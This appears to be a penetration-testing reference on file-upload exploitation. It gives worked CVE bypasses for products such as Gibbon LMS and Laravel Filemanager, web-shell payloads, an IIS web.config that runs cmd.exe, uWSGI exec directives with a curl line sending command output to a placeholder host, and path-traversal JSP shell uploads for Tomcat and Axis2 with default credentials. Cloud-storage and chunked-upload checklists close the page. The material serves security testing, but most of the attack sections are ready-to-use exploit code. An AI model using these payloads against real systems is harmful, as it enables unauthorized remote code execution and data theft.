# Known CVEs, server-specific auto-execution chains, and cloud/object-storage checklist

## Product-specific CVEs (worked bypass shapes)

**UniSharp Laravel Filemanager — CVE-2024-21546**
1. Upload a file named `shell.php.` (trailing dot) with real image magic bytes at the start.
2. Set `Content-Type: image/png`.
3. The server strips the trailing dot and saves it as `shell.php` automatically.
4. Request it from the default storage path: `GET /storage/files/shell.php?cmd=id`

**Gibbon LMS — CVE-2023-45878**
```bash
curl http://target/Gibbon-LMS/modules/Rubrics/rubrics_visualise_saveAjax.php \
  -d 'img=image/png;foo,PD9waHAgc3lzdGVtKCRfR0VUWyJjbWQiXSk7Pz4=&path=shell.php&gibbonPersonID=0000000001'

curl 'http://target/Gibbon-LMS/shell.php?cmd=whoami'
```
Unauthenticated POST, base64-encoded PHP payload in the `img` field, write path controlled by
`path`.

**Ghostscript ≤ 10.03.0 — CVE-2024-29510**: EPS-in-JPG polyglot RCE when Ghostscript is invoked
for image conversion.

**Apache Struts — CVE-2024-53677 (S2-067)**: multipart upload path traversal leading to RCE.

**SOPlanning ≤ 1.53 — CVE-2024-57169**: arbitrary file upload directly to the web root.

**php-heic-to-jpg ≤ 1.0.5 — CVE-2024-48514**: filename-sanitization bypass during HEIC
conversion, resulting in RCE.

**ExifTool — CVE-2021-22204**: RCE via crafted metadata processed by vulnerable ExifTool
versions — relevant when *you* use ExifTool to build polyglots, and directly relevant if the
*target* uses it server-side to strip/process metadata on upload.

General note: image-processing stacks (libvips/Sharp, GraphicsMagick/ImageMagick, Ghostscript,
pdfium) and HEIC/AVIF conversion pipelines continue to accumulate parser CVEs — check dependency
versions when source/SCA data is available, and check for advisories matching the target's stack.

## IIS `web.config` override

Upload a file named `web.config` with `Content-Type: text/plain`, containing a handler mapping
that makes IIS execute an arbitrary extension as ASP:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<configuration>
   <system.webServer>
      <handlers accessPolicy="Read, Script, Write">
         <add name="web_config" path="*.config" verb="*"
            modules="IsapiModule"
            scriptProcessor="%windir%\system32\inetsrv\asp.dll"
            resourceType="Unspecified" requireAccess="Write"
            preCondition="bitness64" />
      </handlers>
      <security>
         <requestFiltering>
            <fileExtensions>
               <remove fileExtension=".config" />
            </fileExtensions>
            <hiddenSegments>
               <remove segment="web.config" />
            </hiddenSegments>
         </requestFiltering>
      </security>
   </system.webServer>
</configuration>
<%@ Language=VBScript %>
<% Response.Write Shell("cmd.exe /c whoami") %>
```

## Jetty — drop-and-run WAR/XML deploy

If you can write into `$JETTY_BASE/webapps/`, a WAR or XML context descriptor deploys and runs
automatically — no additional configuration step needed.

## uWSGI `.ini` upload/edit

```ini
[uwsgi]
; command execution
body = @(exec://whoami)
; exfiltration
extra = @(exec://curl http://your-server.com?c=`whoami`)
```
Executes when the server restarts or when auto-reload triggers. Can sometimes be smuggled inside
an otherwise-valid image or PDF to pass content validation on the way in.

## Tomcat via GZIP + path traversal

If the upload handler accepts `Content-Encoding: gzip` and a query parameter controls where the
file is saved, traverse into the webapps tree and send a gzip-compressed JSP payload as the body:

```
POST /fileupload?token=..%2f..%2f..%2fopt%2ftomcat%2fwebapps%2fROOT%2Fjsp%2F&file=shell.jsp HTTP/1.1
Host: target
Content-Type: application/octet-stream
Content-Encoding: gzip

<gzip-compressed-JSP-payload>
```
```
GET /jsp/shell.jsp?cmd=id
```

## Axis2 SOAP `uploadFile` traversal

```xml
<updw:uploadFile>
  <updw:login>admin</updw:login>
  <updw:password>trubiquity</updw:password>
  <updw:archiveName>shell.jsp</updw:archiveName>
  <updw:jobDirectory>/../../../../opt/tomcat/webapps/ROOT/jsp/</updw:jobDirectory>
  <updw:dataHandler>BASE64_JSP_PAYLOAD</updw:dataHandler>
</updw:uploadFile>
```
```
GET /jsp/shell.jsp?cmd=id
```
Try default credentials (`admin`/`trubiquity` historically) first. If the SOAP port isn't exposed
externally, look for chaining it via an internal SSRF primitive instead.

## Windows NTFS junctions (local access only)

```bash
rmdir C:\Windows\Tasks\Uploads\YOUR-FOLDER-ID
mklink /J C:\Windows\Tasks\Uploads\YOUR-FOLDER-ID C:\xampp\htdocs
```
Upload again afterward — it now lands directly in the webroot.

## Cloud / object-storage checklist

- Presigned URLs should be **short TTL (≤ 60s)** and **single-use** — test whether they're
  actually enforced that way, or reusable/long-lived.
- Check for `bucket-owner-enforced` ACL or Object Lock preventing post-scan overwrites.
- Check whether server-side encryption headers (e.g. `x-amz-server-side-encryption`) are required
  on presigned PUTs, or optional/ignorable.
- Check the IAM role backing the upload flow — is it scoped to `PutObject` only, or can the same
  credentials also `GetObject`/`DeleteObject`?
- Check backend validation of the object key *after* upload — does it reject keys containing
  `../`, control characters, `%2f`, or unicode homoglyphs that might bypass a prefix-only
  allowlist?
- For compute workers that process uploads server-side, check whether they're reachable via SSRF
  and whether IMDSv2 is enforced (relevant to `ssrf`'s cloud-metadata material too).
- For presigned POST policies specifically: verify the policy's `conditions` actually constrain
  `content-type`, size, and key prefix — and check whether the *actual* `Content-Type` at
  processing time is re-verified, or only checked against the policy at issuance.
- Check ETag/MD5 handling — does the server reject a mismatched `Content-MD5`? (Be aware S3
  multipart uploads have different ETag semantics than single-part.)
- Check whether newly uploaded objects are quarantined/scanned before being published to a
  public-facing bucket, and whether that publish step is a separate, read-only bucket.
- CDN/image-pipeline sources: if the pipeline accepts a remote `?url=` source, treat it as `ssrf`
  — check for private-IP/localhost/metadata-endpoint blocking and DNS-rebinding protection.

## Chunked/streaming upload considerations

- Proxies may stream multipart chunks to the backend before the full file is received — confirm
  the backend validates the *complete* file after full receipt, not just the first chunk.
- Parallel/multipart chunk races: check whether uploads are held in a quarantine path until all
  parts and validations complete, with direct reads from the temp/quarantine location denied.
